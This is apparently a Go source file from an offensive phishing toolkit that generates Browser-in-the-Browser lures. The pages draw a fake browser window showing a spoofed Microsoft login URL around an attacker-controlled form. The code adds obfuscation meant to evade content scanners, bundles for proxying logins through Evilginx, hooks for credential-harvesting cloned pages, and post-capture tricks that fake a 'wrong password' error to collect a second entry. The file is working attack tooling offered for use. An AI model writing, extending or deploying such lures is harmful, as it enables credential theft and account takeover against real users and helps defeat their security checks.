package webweapon

// Browser-in-the-Browser (BITB) lure builder.
//
// THE TRICK (T1036.005 + T1056.003): the victim clicks "Sign in with Microsoft" on a
// page the attacker controls. Instead of a real popup, the page draws a pixel-accurate
// fake OS browser window — title bar, window controls, padlock, and a URL bar showing
// login.microsoftonline.com. The login form inside is the attacker's. The one check a
// security-aware user has been trained to perform (read the URL) now returns the right
// answer, because the URL bar is a <span>.
//
// Originally by @mrd0x. Two sources are ported here:
//
//   - surya-dev-singh/BITB-framwork — the classic iframe form: one page, fake window,
//     <iframe> to the target. Self-contained and offline-capable, which is why it is
//     this builder's primary mode. Its own assets are NOT reused: it pulls jQuery from
//     googleapis, remixicon from jsdelivr and favicons from google.com/s2/favicons, so
//     the "self-contained" page makes three third-party requests before it renders.
//     Every one of those is removed here (see bitb_chrome.go, deviations 3 and 4).
//
//   - waelmas/frameless-bitb (BSD-3-Clause) — the window chrome, which is far better
//     than surya-dev-singh's, AND the frameless technique: no iframe at all, so Microsoft's
//     and Google's framebusters have nothing to break. That one is not a single file;
//     it is an Apache mod_substitute deployment in front of Evilginx, so it is emitted
//     as a BUNDLE (see bitb_frameless.go).
//
// HONEST DIVISION OF LABOUR: this builder produces the WINDOW. It does not harvest
// credentials, proxy a login flow or defeat MFA — that is Evilginx's job, and the
// frameless bundle is the glue for it. The iframe mode framing a real login page will
// be broken by any site that sets X-Frame-Options/CSP frame-ancestors, which includes
// every major IdP; it is for targets that do not, or for your own cloned form.

import (
	"errors"
	"fmt"
	"html"
	"math/rand"
	"net/url"
	"strings"
)

// BITBOptions configures a Browser-in-the-Browser lure.
type BITBOptions struct {
	// TargetURL is what the fake URL bar displays. In iframe mode it is also what the
	// window actually loads, which is the whole point: the displayed and the loaded
	// URL are the same string, so there is nothing to get out of sync.
	TargetURL string
	// Mode selects the artifact: "iframe" (default — one self-contained .html) or
	// "frameless" (an Apache/Evilginx injection bundle, see BITBBundle).
	Mode string

	// WindowTitle is the fake window's title bar text. Empty derives one from the host
	// the way a browser would ("Sign in — <host>").
	WindowTitle string

	// Chrome selects the browser/OS window chrome; ChromeMode the colour scheme
	// ("" native | light | dark | auto), exactly as in the ClickFix designer.
	Chrome     ChromeKind
	ChromeMode string

	// Lang localises the site-information panel and the trigger button. These are real
	// Chrome UI strings, so a German victim seeing "Connection is secure" in an
	// otherwise German window is the same tell the ClickFix steps had.
	Lang string

	// Obfuscate hides the giveaway strings (spoofed host, window title, panel text)
	// from static scanners. See BITBObfuscations for what it does and does not buy.
	Obfuscate BITBObf
	Seed      int64

	// Page is the lure page as a BLOCK MODEL (see lure.go) — the WYSIWYG path: every
	// operator string is escaped, the markup is generated, and two builds of the same
	// campaign are byte-identical. This is what the designer edits.
	Page *LurePage
	// Landing is the raw-HTML alternative, inlined verbatim. It wins over the preset
	// default but loses to Page, so the designer's model is always authoritative when
	// present. Whatever is supplied runs in the lure's origin — intended (it is the
	// operator's page), and the reason the designer preview is sandboxed.
	Landing string
	// WindowHTML is the document shown INSIDE the fake window.
	//
	// WHY THIS EXISTS SEPARATELY FROM Landing, which is the whole point of the
	// BITB trick and was wrong until now. Landing is the page BEHIND the window
	// (#bitb-landing, z-index 1). The window's own content is #pop-frame
	// (z-index 9998), and in iframe mode it loads TargetURL.
	//
	// A cloned login page cannot be loaded that way — X-Frame-Options blocks
	// every major IdP, which is the documented rest-gap — so the Login Clone
	// handoff put the clone into Landing instead and the code claimed
	// "bitbOpen() will show it in the BITB window via the landing mechanism".
	// THERE IS NO SUCH MECHANISM. Measured in the designer preview: the window
	// rendered blank white over a cloned form sitting unstyled behind it, which
	// is the exact inverse of the trick.
	//
	// So a cloned page goes HERE, as the window frame's srcdoc, and Landing
	// keeps doing its job: the pretext page the victim was looking at when the
	// window appeared.
	WindowHTML string
	// NoCloneBackdrop keeps a cloned page's wallpaper INSIDE the window instead
	// of moving it behind. Off by default, because the default is the one that
	// composes: a full-screen image cropped into a 660 px frame is the thing a
	// victim notices first. Worth turning on for a MAXIMISED window, where the
	// frame is the screen and the crop disappears.
	NoCloneBackdrop bool
	// PostCapture names what the window does once a cloned page has harvested
	// credentials: "error", "expired", "redirect" or "custom". Empty means
	// "error", which is the only one of the four that lets the victim try again
	// — and a second attempt is where a clean credential usually comes from,
	// because the first is as likely to be a typo as anything else.
	//
	// WHAT IT REPLACES. The Login Clone handoff injected a logger whose last act
	// was `window.bitbOpen()` — it re-opened the window the victim was already
	// looking at, which is visible nonsense and the one moment the whole
	// composition has to hold.
	PostCapture string
	// PostCaptureText overrides the message. The built-in strings are
	// deliberately GENERIC phrasings rather than any provider's exact wording:
	// a brand-exact error message is both a trademark decision and a perfect
	// static signature, which is the same line the brand skins draw. An
	// operator who wants the real string types it here.
	PostCaptureText string
	// TriggerText overrides the preset's open-button label. Ignored once Page or
	// Landing is supplied: those carry their own button, which must either be a
	// data-bitb-open element or call window.bitbOpen().
	TriggerText string

	// Window geometry in CSS pixels. All zero centres a 660x600 window, which is what
	// upstream hardcodes. The designer writes the operator's dragged/resized position
	// here, so what they positioned on the canvas is what gets built.
	WinX, WinY, WinW, WinH int

	// Favicon replaces the tab icon of the LURE page, and TabIcon the icon inside the
	// fake window's title bar. Both are embedded as data URIs (sniffed type, same rules
	// as the ClickFix logo — see logoMarkup).
	Favicon []byte
	TabIcon []byte

	// AutoOpen draws the fake window immediately instead of waiting for a click. It is
	// more aggressive and less believable: a browser window that appears without a
	// gesture is exactly what popup blockers exist to prevent.
	AutoOpen bool

	// ── frameless mode only ──
	//
	// FramelessDomain is the phishing domain Apache will serve (bare hostname). It
	// goes into the vhost's ServerName and the certificate paths, so it is required.
	FramelessDomain string
	// Upstream is the reverse proxy target; empty means DefaultUpstream, i.e. Evilginx
	// on 127.0.0.1:8443.
	Upstream string
	// ContentSelector names the element of the PROXIED page that is moved into the fake
	// window. Empty means DefaultContentSelector (".win-scroll", correct for the
	// Microsoft/O365 phishlet and wrong for anything else).
	ContentSelector string
	// DonePath is the path that means the login flow finished; the window closes there
	// instead of hanging over the post-auth redirect.
	DonePath string

	// Preview renders with every side effect disabled: the frame does NOT load the
	// target, and a banner says so. The designer renders this in the OPERATOR's own
	// browser, so a live preview would make the console fetch the phishing target and
	// put that request in the operator's own history and egress logs.
	Preview bool
}

// BITBObf selects the string-obfuscation method.
type BITBObf string

const (
	BITBObfNone BITBObf = "none"
	// BITBObfRevB64 is upstream frameless-bitb's own scheme, ported: base64, then the
	// string reversed, wrapped as OBFS…END and decoded at load.
	BITBObfRevB64 BITBObf = "revb64"
	// BITBObfCharCode emits String.fromCharCode(...) instead, which survives a scanner
	// that has learned to look for base64 but is bulkier.
	BITBObfCharCode BITBObf = "charcode"
)

// BITBObfuscations lists the methods for the designer.
func BITBObfuscations() []ObfuscationInfo {
	return []ObfuscationInfo{
		{Key: string(BITBObfNone), Label: "None (readable)",
			Note: "The spoofed hostname and window title sit in the HTML as plain text. Easiest to review — and the easiest possible string match for a content scanner: a page whose body contains \"login.microsoftonline.com\" but which is not that site."},
		{Key: string(BITBObfRevB64), Label: "Reversed base64 (upstream's scheme)",
			Note: "frameless-bitb's own method, ported 1:1: base64 then reversed, decoded at load. Defeats a plain substring search for the spoofed domain. It does NOT hide anything from a scanner that renders the page, and the OBFS…END wrapper is itself a fingerprint."},
		{Key: string(BITBObfCharCode), Label: "Character codes",
			Note: "String.fromCharCode(108,111,103,…). Survives base64-aware scanners, costs ~4x the bytes, and a long fromCharCode list is suspicious in its own right."},
	}
}

// BITBTechniques / BITBRestGaps mirror the honesty surface of the other builders.
func BITBTechniques() []string {
	return []string{"T1566.002", "T1056.003", "T1036.005", "T1204.001"}
}

func BITBRestGaps() []string {
	return []string{
		"This builder makes the WINDOW, not the credential theft. It does not proxy a login flow, capture a password or defeat MFA — pair it with a reverse proxy (Evilginx) or your own cloned form. On its own it is a convincing frame around an empty stage.",
		"IFRAME MODE IS BLOCKED BY EVERY MAJOR IdP. Microsoft, Google, Okta and Apple all send X-Frame-Options/CSP frame-ancestors, so the frame renders empty or the page framebusts. That is precisely why the frameless mode exists — and why upstream wrote it. Use iframe mode for targets that do not set those headers, or for a form you host yourself.",
		"THE FAKE WINDOW CANNOT LEAVE THE PAGE. Dragging it outside the real browser viewport is impossible, it does not appear in the OS window list or Alt-Tab, it has no real shadow against the desktop, and resizing the real window reflows it. A victim who tries any of those sees it break.",
		"A password manager will not autofill the fake form, because the real origin is the attacker's. For a user who relies on one, the absence of autofill on a familiar login page is a louder signal than the URL ever was.",
		"Mobile and narrow viewports are where this falls apart: a desktop browser window drawn inside a phone screen looks like what it is. The builder renders it anyway rather than silently refusing — check the preview at mobile width before you send it.",
		"The chrome is Chrome-on-Windows and Chrome-on-macOS only, because those are the two upstream ships. A Firefox or Safari user gets a window that is subtly the wrong browser; auto-detection picks the OS, not the browser, and a privacy browser can defeat even that.",
		"Obfuscation hides the spoofed domain from a text search, not from anything that renders the page: after load the DOM contains the real strings, and the decoder is in the file next to them.",
		"AN OBFUSCATED BUILD REQUIRES JAVASCRIPT. The markup then carries the token instead of the text, so with JS disabled the victim sees an OBFS…END string or an empty URL bar — worse than no obfuscation. Upstream has the same property; the unobfuscated build is the one that degrades gracefully.",
		"The frameless bundle is a DEPLOYMENT, not a file: it needs a Linux host, Apache with mod_substitute/mod_proxy, a running Evilginx, a domain and trusted TLS. This tool generates the configuration and assets; it does not and cannot stand that up for you, and none of it is exercised by this project's test suite (see the E2E log for exactly what was and was not verified).",
	}
}

// BITB builds the artifact for the selected mode. For "frameless" it returns the
// bundle's tar.gz — see BITBBundle for the file list and why it is not one page.
func BITB(o BITBOptions) ([]byte, error) {
	switch normLower(o.Mode) {
	case "", "iframe":
		return bitbPage(o)
	case "frameless":
		return BITBBundle(o)
	default:
		return nil, fmt.Errorf("unknown BITB mode %q (want iframe or frameless)", o.Mode)
	}
}

// bitbPage renders the single self-contained iframe-mode lure.
func bitbPage(o BITBOptions) ([]byte, error) {
	u, err := parseTarget(o.TargetURL)
	if err != nil {
		return nil, err
	}
	ck := resolveChromeKind(o.Chrome)
	ct := chromeThemes[ck]
	pal, darkBlock := ct.resolve(o.ChromeMode)
	loc := LocaleFor(o.Lang)

	favicon, err := faviconLink(o.Favicon, "favicon")
	if err != nil {
		return nil, err
	}
	tabIcon := icoGlobe
	if len(o.TabIcon) > 0 {
		m, err := imgTag(o.TabIcon, "tab icon", 16)
		if err != nil {
			return nil, err
		}
		tabIcon = m
	}

	title := firstNonEmpty(o.WindowTitle, defaultWindowTitle(u, loc))

	// THE WALLPAPER GOES BEHIND THE WINDOW, THE CARD STAYS IN IT.
	//
	// A branded IdP page is a full-screen image with a ~440 px card centred on
	// it. Keeping both in the window crops the image into a 660 px frame and
	// leaves the lure page an empty rectangle; splitting them uses both halves
	// of the composition for what each is for.
	//
	// Done HERE rather than in the console so it applies to every caller — the
	// REPL and the API build the same page as the designer.
	if s := strings.TrimSpace(o.WindowHTML); s != "" && !o.NoCloneBackdrop {
		if sp := SplitClonedLogin(s); sp.Background != "" {
			o.WindowHTML = sp.Window
			// The operator's own choice wins: an explicitly set page background
			// is not overwritten by a clone's.
			if o.Page != nil {
				if o.Page.Background == "" {
					o.Page.Background = sp.Background
				}
			} else if strings.TrimSpace(o.Landing) == "" {
				// No block model and no raw landing, so lureHTML would fall back
				// to the doc-portal preset. Build that same preset here and give
				// it the wallpaper, which keeps the fallback a real preset — the
				// reason lureHTML uses one rather than a hand-written default.
				pg := LurePresetPage("doc-portal", loc)
				pg.Background = sp.Background
				o.Page = &pg
			} else {
				// A RAW LANDING KEEPS ITS WALLPAPER IN THE WINDOW, and that is
				// deliberate rather than an oversight: raw HTML is the
				// operator's own document, and wrapping it in a container to
				// paint a background behind it would change markup they wrote.
				// Put the window back the way it was so nothing is silently
				// half-applied.
				o.WindowHTML = s
			}
		}
	}

	landing, err := lureHTML(o, loc)
	if err != nil {
		return nil, err
	}

	// The frame is a SIBLING of the window, not a child, matching upstream: in
	// frameless mode the content is the real page's own element and cannot be moved
	// into the window, and keeping one geometry model means one set of drag maths for
	// both modes.
	frame := `<iframe id="pop-frame" src="" title=""></iframe>`
	// A supplied window document replaces the URL load entirely. Same reasoning
	// as landingBody: a complete document needs to BE a document, and srcdoc is
	// the only way to give one to a frame without a request.
	if s := strings.TrimSpace(o.WindowHTML); s != "" {
		frame = `<iframe id="pop-frame" srcdoc="` +
			html.EscapeString(windowDocument(s, o, u.String())) +
			`" title=""></iframe>`
	}

	// render() is single-pass: a placeholder inside an inserted VALUE is not rescanned,
	// so the shared CSS has to be rendered before it is handed to the layout. Shipping
	// it raw put a literal "{{font}}" in the stylesheet.
	sharedCSS, err := render(bitbSharedCSS, map[string]string{"font": ct.Font})
	if err != nil {
		return nil, err
	}

	js, err := bitbJS(o, u, ck, title, loc)
	if err != nil {
		return nil, err
	}
	banner := ""
	if o.Preview {
		banner = `<div id="pvbanner"></div>`
	}

	mk := bitbMarkup(o.Obfuscate, bitbValues(u, title, loc))

	page, err := render(ct.Layout, map[string]string{
		"lang":         loc.Code,
		"font":         ct.Font,
		"vars":         pal.vars(),
		"dark_block":   darkBlock,
		"shared_css":   sharedCSS,
		"kind_css":     ct.KindCSS,
		"title":        html.EscapeString(stripTags(mk["title"])),
		"favicon":      favicon,
		"tabicon":      tabIcon,
		"win_title":    html.EscapeString(mk["title"]),
		"uri_prefix":   html.EscapeString(mk["pre"]),
		"uri_host":     html.EscapeString(mk["host"]),
		"uri_path":     html.EscapeString(mk["path"]),
		"ssl_host":     html.EscapeString(mk["host"]),
		"ssl_secure":   html.EscapeString(mk["s1"]),
		"ssl_cookies":  html.EscapeString(mk["s2"]),
		"ssl_settings": html.EscapeString(mk["s3"]),
		"landing":      landing,
		"frame":        frame,
		"banner":       banner,
		"js":           js,
	})
	if err != nil {
		return nil, err
	}
	return []byte(page), nil
}

// parseTarget validates the spoofed URL. A BITB with a malformed or scheme-less URL
// renders a URL bar that reads wrong, which defeats the entire technique, so this is a
// hard error rather than a best-effort fixup.
func parseTarget(raw string) (*url.URL, error) {
	s := strings.TrimSpace(raw)
	if s == "" {
		return nil, errors.New("no target URL to show in the fake address bar")
	}
	u, err := url.Parse(s)
	if err != nil {
		return nil, fmt.Errorf("target URL: %w", err)
	}
	if u.Scheme == "" || u.Host == "" {
		return nil, fmt.Errorf("target URL %q needs a scheme and a host (e.g. https://login.microsoftonline.com/)", s)
	}
	if u.Scheme != "https" && u.Scheme != "http" {
		return nil, fmt.Errorf("target URL scheme %q is not http(s)", u.Scheme)
	}
	if u.Scheme == "http" {
		// Not refused — an internal target may genuinely be http — but the padlock
		// this window draws would then be a lie the victim's own browser contradicts
		// on the surrounding page.
		return u, nil
	}
	return u, nil
}

func uriPath(u *url.URL) string {
	p := u.EscapedPath()
	if p == "" {
		p = "/"
	}
	if u.RawQuery != "" {
		p += "?" + u.RawQuery
	}
	return p
}

// defaultWindowTitle imitates what a browser puts in a window title: the page's own
// title, then the browser name. Without knowing the target's title, the host is the
// honest stand-in.
func defaultWindowTitle(u *url.URL, loc Locale) string {
	return loc.BITBSignIn + " \u2014 " + u.Host
}

func resolveChromeKind(k ChromeKind) ChromeKind {
	switch ChromeKind(normLower(string(k))) {
	case ChromeMac:
		return ChromeMac
	case ChromeAuto, ChromeWindows, "":
		return ChromeWindows // auto renders Windows and swaps at runtime
	default:
		return ChromeWindows
	}
}

// headHeight is the chrome's title+URL bar height, which is how far down the framed
// content starts. Upstream hardcodes a 50px offset tuned to one specific proxied page;
// deriving it from the chrome means the frame lines up for every combination instead.
func headHeight(k ChromeKind) int {
	if k == ChromeMac {
		return 30 + 28
	}
	return 30 + 34
}

// lureHTML resolves the landing page. Precedence, and why:
//
//  1. Page — the block model. Authoritative when present, because it is what the
//     designer shows the operator; silently preferring raw HTML over the thing on
//     screen would be the worst possible surprise.
//  2. Landing — raw HTML, verbatim. The escape hatch for a cloned page.
//  3. The doc-portal preset. NOT a hand-written default: making the fallback a real
//     preset means the out-of-the-box page is the same object the designer can edit,
//     so there is no "default page" that behaves differently from every other one.
func lureHTML(o BITBOptions, loc Locale) (string, error) {
	if o.Page != nil {
		return RenderLure(*o.Page, o.Preview)
	}
	if strings.TrimSpace(o.Landing) != "" {
		return landingBody(o.Landing, o.Preview), nil
	}
	p := LurePresetPage("doc-portal", loc)
	if s := strings.TrimSpace(o.TriggerText); s != "" {
		for i := range p.Blocks {
			if p.Blocks[i].Kind == KindButton {
				p.Blocks[i].Text = s
			}
		}
	}
	return RenderLure(p, o.Preview)
}

// landingBody prepares raw landing HTML for insertion into #bitb-landing.
//
// A CLONED LOGIN PAGE IS A COMPLETE DOCUMENT AND CANNOT GO INTO A <div>. The
// landing is inlined as `<div id="bitb-landing">{{landing}}</div>`, and when the
// value is a whole document the HTML parser DISCARDS its <html>, <head> and
// <body> tags — so everything that makes a real login page look like itself,
// which on every major IdP lives in the head as <style> and <link>, is thrown
// away. The content survives in the DOM, unstyled, and the result is the
// landing div's own #eef0f3 background with a bare input floating in the
// corner. Measured in the designer's preview: 18 268 bytes of srcdoc
// containing the cloned form, rendering as a blank grey page.
//
// So a complete document gets its OWN document, as an iframe with srcdoc. The
// clone's head, styles and scripts are then parsed as what they are.
//
// NO sandbox ATTRIBUTE, deliberately. `allow-scripts` without
// `allow-same-origin` puts the frame in a UNIQUE OPAQUE ORIGIN, and the
// credential logger a cloned page carries POSTs its harvest with
// `Content-Type: application/json` — which from an opaque origin is a
// non-simple cross-origin request and dies at the preflight. Sandboxing the
// frame would therefore break the one thing the page exists to do. Without the
// attribute, a srcdoc frame inherits the embedder's origin and the POST is
// same-origin.
//
// A FRAGMENT IS LEFT ALONE. The raw-HTML escape hatch is also used for
// snippets, and wrapping a snippet in its own document would break the one
// thing it is for: being part of the lure page.
func landingBody(landing string, preview bool) string {
	if !landingIsWholeDocument(landing) {
		return landing
	}
	return `<iframe id="bitb-clone" title="" srcdoc="` +
		html.EscapeString(landingWithOpenBridge(landing, preview)) + `"></iframe>`
}

// PostCaptureKinds are the behaviours offered after a harvest, with the reason
// each one exists. Returned to the designer so the dropdown and this file cannot
// disagree about what is supported.
func PostCaptureKinds() []ObfuscationInfo {
	return []ObfuscationInfo{
		{Key: "error", Label: "Wrong password — let them retry",
			Note: "An inline error above the form and the password field cleared. The ONLY one of " +
				"these that produces a second attempt, which is usually where the clean " +
				"credential comes from: a first entry is as likely to be a typo as anything else. " +
				"It is also the least suspicious, because it is what a real wrong password does."},
		{Key: "expired", Label: "Session expired — sign in again",
			Note: "The same inline message with different wording. Fits a lure whose pretext was " +
				"already \"your session timed out\", so the story stays consistent."},
		{Key: "redirect", Label: "Redirect to the real site",
			Note: "Sends the WHOLE page to the target URL, not just the window — a redirect inside " +
				"the frame would hit the X-Frame-Options that made the clone necessary in the " +
				"first place. The victim lands on the genuine sign-in and most will assume they " +
				"mistyped. Nothing is captured after this point."},
		{Key: "custom", Label: "Custom message",
			Note: "Your own text, shown the same way as the two above. Use this for a " +
				"provider's exact wording: the built-in strings are generic on purpose, because a " +
				"brand-exact message is both a trademark decision and a perfect static signature."},
	}
}

// postCaptureText is the message shown for a kind.
func postCaptureText(kind, custom string) string {
	if s := strings.TrimSpace(custom); s != "" {
		return s
	}
	switch normLower(kind) {
	case "expired":
		return "Your session has expired. Please sign in again."
	default:
		return "Your account or password is incorrect. Please try again."
	}
}

// windowDocument prepares the document shown inside the fake window.
//
// It carries two hooks, both of which a cloned page's own credential logger
// calls by name:
//
//	window.bitbOpen()      — kept for compatibility: the designer's placeholder
//	                         text documents it and a hand-pasted clone will call
//	                         it. Inside the window it is a no-op by nature (the
//	                         victim is already looking at the window), so it is
//	                         routed to the parent like everywhere else rather
//	                         than being silently dropped.
//	window.bitbCaptured()  — what to do after the harvest. This is the hook that
//	                         replaces the old `bitbOpen()` call, which re-opened
//	                         a window that was already open.
func windowDocument(doc string, o BITBOptions, target string) string {
	kind := normLower(o.PostCapture)
	if kind == "" {
		kind = "error"
	}
	var act string
	if kind == "redirect" {
		// The TOP document, not this frame: a frame navigation to the real IdP
		// hits the same X-Frame-Options that made the clone necessary. Falls
		// back to this frame if the parent is unreachable, which is the
		// designer preview's sandbox and where nothing should happen anyway.
		act = "try{top.location.replace(" + jsString(target) + ");return;}catch(e){}" +
			"try{location.replace(" + jsString(target) + ");}catch(e){}"
	} else {
		act = "var m=document.getElementById('rd-pc');" +
			"if(!m){m=document.createElement('div');m.id='rd-pc';" +
			// Inline styling only: the message must not depend on the cloned
			// page's stylesheet, which may name nothing usable.
			"m.setAttribute('style','margin:10px 0;color:#a80000;font-size:13px;line-height:1.4');" +
			"var f=document.querySelector('form')||document.body;" +
			"f.insertBefore(m,f.firstChild);}" +
			"m.textContent=" + jsString(postCaptureText(kind, o.PostCaptureText)) + ";" +
			// Clear the secret so the retry is a fresh entry rather than the
			// browser re-submitting the same value.
			"document.querySelectorAll('input[type=password]').forEach(function(el){el.value='';});"
	}

	open := "try{if(parent&&parent!==window&&parent.bitbOpen){parent.bitbOpen();return;}}catch(e){}"
	if o.Preview {
		open += "try{parent.postMessage('rd-bitb-open','*');}catch(e){}"
	}
	bridge := "\n<script>(function(){" +
		"window.bitbOpen=function(){" + open + "};" +
		"window.bitbCaptured=function(){" + act + "};" +
		"})();</script>\n"
	if i := strings.LastIndex(strings.ToLower(doc), "</body>"); i >= 0 {
		return doc[:i] + bridge + doc[i:]
	}
	return doc + bridge
}

// landingIsWholeDocument reports whether raw landing HTML is a complete
// document rather than a fragment meant to sit inside the lure page.
func landingIsWholeDocument(s string) bool {
	l := strings.ToLower(s)
	return strings.Contains(l, "<!doctype html") || strings.Contains(l, "<html")
}

// landingWithOpenBridge adds the bridge that keeps `window.bitbOpen()` working
// from inside the frame.
//
// THE DOCUMENTED CONTRACT IS window.bitbOpen(), which the designer's own
// placeholder text tells the operator to call, and a cloned page pasted by hand
// will call exactly that. Inside its own frame that resolves to the FRAME's
// window, where the function does not exist — so the contract has to be
// honoured rather than changed, or every clone already written against it
// breaks silently with a click that does nothing.
//
// A DIRECT CALL IN A DELIVERED PAGE, postMessage ONLY IN THE PREVIEW. The
// frame is same-origin with the lure page in a real build, so
// `parent.bitbOpen()` is all it takes. The designer's preview is the exception:
// its outer frame carries `sandbox="allow-scripts"`, the nested frame inherits
// the flags, and without `allow-same-origin` each sandboxed document is its own
// opaque origin — so reaching into the parent throws and only postMessage
// crosses.
//
// The fallback is therefore gated on the preview rather than always present,
// because TestDesignerBridgeIsAbsentFromLiveBuilds is right: a delivered page
// that can postMessage to whatever framed it is a channel out of the page
// nobody asked for. The first version of this added the listener
// unconditionally and that test caught it.
func landingWithOpenBridge(doc string, preview bool) string {
	call := "try{if(parent&&parent!==window&&parent.bitbOpen){parent.bitbOpen();return;}}catch(e){}"
	if preview {
		call += "try{parent.postMessage('rd-bitb-open','*');}catch(e){}"
	}
	bridge := "\n<script>(function(){window.bitbOpen=function(){" + call +
		"};})();</script>\n"
	// Before </body> when there is one, so the bridge lands inside the document
	// it belongs to rather than being hoisted by the parser.
	if i := strings.LastIndex(strings.ToLower(doc), "</body>"); i >= 0 {
		return doc[:i] + bridge + doc[i:]
	}
	return doc + bridge
}

// ── behaviour ────────────────────────────────────────────────────────────────

// bitbJS assembles the window behaviour. Plain DOM: upstream is jQuery-based and
// injects jQuery from googleapis, which would make a "self-contained" lure phone home
// before it renders.
func bitbJS(o BITBOptions, u *url.URL, ck ChromeKind, title string, loc Locale) (string, error) {
	r := rand.New(rand.NewSource(o.Seed)) //nolint:gosec // per-build variety, not secrecy
	name := func() string { return jsIdent(r) }
	vWin, vShell, vFrame, vPos := name(), name(), name(), name()

	autoSwap := ""
	if ChromeKind(normLower(string(o.Chrome))) == ChromeAuto {
		mac := chromeThemes[ChromeMac]
		macPal, macDark := mac.resolve(o.ChromeMode)
		css := ":root{" + macPal.vars() + "}body{font-family:" + mac.Font + "}" + mac.KindCSS + macDark
		var err error
		autoSwap, err = render(bitbAutoChromeJS, map[string]string{"mac_css": jsString(css)})
		if err != nil {
			return "", err
		}
	}
	banner := ""
	designer := ""
	if o.Preview {
		banner = bitbBannerJS
		// The designer bridge exists ONLY in a preview build. A delivered lure must not
		// carry code that describes its own editor, and above all must not postMessage
		// anything to a parent frame — on a real victim that would be a channel out of
		// the page that nobody asked for.
		designer = bitbDesignerJS
	}

	// Obfuscated strings are decoded at load into the same nodes, so the obfuscation
	// never changes the rendered result — only the bytes on disk.
	dec, strs := bitbStrings(o.Obfuscate, bitbValues(u, title, loc))

	// The frame's URL is obfuscated by the same method. It is the one place the host
	// has to exist for the browser, so leaving it plain would hand a scanner the string
	// the rest of the page just hid.
	//
	// EXCEPTION: when WindowHTML is supplied (i.e. from Login Clone), the window
	// frame already carries that document as srcdoc. Loading the real URL would be
	// blocked by X-Frame-Options on every major IdP — the exact rest-gap the BITB
	// docs warn about — and would also throw the cloned document away.
	frameSrc := jsString(u.String())
	switch BITBObf(normLower(string(o.Obfuscate))) {
	case BITBObfRevB64:
		frameSrc = "D(" + jsString(revB64(u.String())) + ")"
	case BITBObfCharCode:
		frameSrc = charCodeJS(u.String())
	}
	// In PREVIEW there is no URL in the file at all. The designer renders this in the
	// operator's own browser, so the strongest guarantee is that the target simply is
	// not there to load — not a runtime flag that could be flipped.
	//
	// A SUPPLIED WINDOW DOCUMENT also skips the load, because it already has one:
	// the frame carries it as srcdoc and assigning .src would replace it.
	//
	// WHAT THIS CONDITION USED TO SAY, AND WHY IT WAS WRONG. It skipped the load
	// whenever a LANDING was set, on the reasoning that a Login Clone landing
	// "already has the form + credential logger" and the real URL would hit
	// X-Frame-Options. Both halves were off: the clone belongs in the window and
	// not in the landing (see WindowHTML), and a landing that is simply an
	// operator's own pretext HTML — the documented use of that field — then left
	// the fake window permanently EMPTY, with nothing in the code saying so.
	frameLoad := "  " + vFrame + ".src=" + frameSrc + ";"
	if o.Preview || strings.TrimSpace(o.WindowHTML) != "" {
		frameLoad = ""
	}

	// The receiving half of the clone bridge, and ONLY in the designer preview
	// with a whole-document clone — which is the only combination that needs
	// it. A real build's clone frame is same-origin and calls parent.bitbOpen()
	// directly, so no listener has to exist; see
	// TestDesignerBridgeIsAbsentFromLiveBuilds for why that matters.
	cloneBridge := ""
	if o.Preview && landingIsWholeDocument(o.Landing) {
		cloneBridge = "window.addEventListener('message',function(e){" +
			"if(e&&e.data==='rd-bitb-open'){openWin();}});"
	}

	return render(bitbBehaviour, map[string]string{
		"clone_bridge": cloneBridge,
		"frame_load":   frameLoad,
		"auto_open":    boolJS(o.AutoOpen),
		"head_h":       fmt.Sprintf("%d", headHeight(ck)),
		"geom":         bitbGeomJS(o),
		"designer_js":  designer,
		"obf_decoder":  dec,
		"obf_strings":  strs,
		"v_win":        vWin,
		"v_shell":      vShell,
		"v_frame":      vFrame,
		"v_pos":        vPos,
		"auto_chrome":  autoSwap,
		"banner_js":    banner,
	})
}

// bitbGeomJS emits the operator's window geometry, or nothing when it is at the
// default. Emitting "G=null" for an unpositioned build keeps the live artifact free of
// numbers that only the designer cares about.
func bitbGeomJS(o BITBOptions) string {
	if o.WinX == 0 && o.WinY == 0 && o.WinW == 0 && o.WinH == 0 {
		return "null"
	}
	return fmt.Sprintf("{x:%d,y:%d,w:%d,h:%d}", o.WinX, o.WinY, o.WinW, o.WinH)
}

// bitbBehaviour — the window mechanics, ported from frameless-bitb/pages/secondary/
// script.js: centred initial size, drag by the title bar, double-click or the maximize
// button to enlarge, close, and the padlock dropdown.
//
// NOT ported: localStorage persistence of the window position. Upstream needs it
// because the proxied login flow navigates between pages and the window must survive;
// a single-file iframe lure never navigates, so persisting it would only leave
// localStorage keys behind as an artifact for no benefit.
//
// Placeholders: {{frame_load}} {{auto_open}} {{head_h}} {{obf_decoder}} {{obf_strings}}
// {{v_win}} {{v_shell}} {{v_frame}} {{v_pos}} {{auto_chrome}} {{banner_js}} {{geom}}
// {{designer_js}}
//
// There is deliberately no PREVIEW flag. A runtime guard would mean every LIVE build
// still carried the string "PREVIEW" — a free fingerprint for this generator — and the
// target URL would still be in the file during a preview. Instead the preview build
// simply does not contain the load statement or the URL at all.
const bitbBehaviour = `var {{v_win}}=document.getElementById('pop-window'),
    {{v_shell}}=document.getElementById('pop-shell'),
    {{v_frame}}=document.getElementById('pop-frame'),
    DIM=document.getElementById('bitb-dim');
var HEAD={{head_h}};
var W=660,H=600,WMAX=900,HMAX=600,big=false;
// G is the operator's saved geometry, or null for the centred default.
var G={{geom}};
{{obf_decoder}}
{{obf_strings}}

// Paint the spoofed strings. With obfuscation off this is a no-op assignment of the
// same text that is already in the markup, which keeps one code path for both.
function paint(){
  var set=function(id,v){var e=document.getElementById(id);if(e&&v){e.textContent=v;}};
  set('pop-uri-prefix',S.pre);set('pop-uri-host',S.host);set('pop-uri-path',S.path);
  set('pop-title-text',S.title);set('pop-ssl-head-title',S.host);
  set('pop-ssl-text-1',S.s1);set('pop-ssl-text-2',S.s2);set('pop-ssl-text-3',S.s3);
  if(S.title){try{document.title=S.title;}catch(e){}}
}

function {{v_pos}}(){
  var w=big?WMAX:W,h=big?HMAX:H,left,top;
  if(G&&!big){ w=G.w||w; h=G.h||h; left=G.x; top=G.y; }
  else{
    left=Math.max(0,Math.round((window.innerWidth-w)/2));
    top=Math.max(0,Math.round((window.innerHeight-h)/2));
  }
  place(left,top,w,h);
}

function place(left,top,w,h){
  var s=function(el,o){if(!el){return;}for(var k in o){el.style[k]=o[k];}};
  s({{v_win}},{width:w+'px',height:h+'px',left:left+'px',top:top+'px'});
  s({{v_shell}},{width:w+'px',height:h+'px',left:left+'px',top:top+'px'});
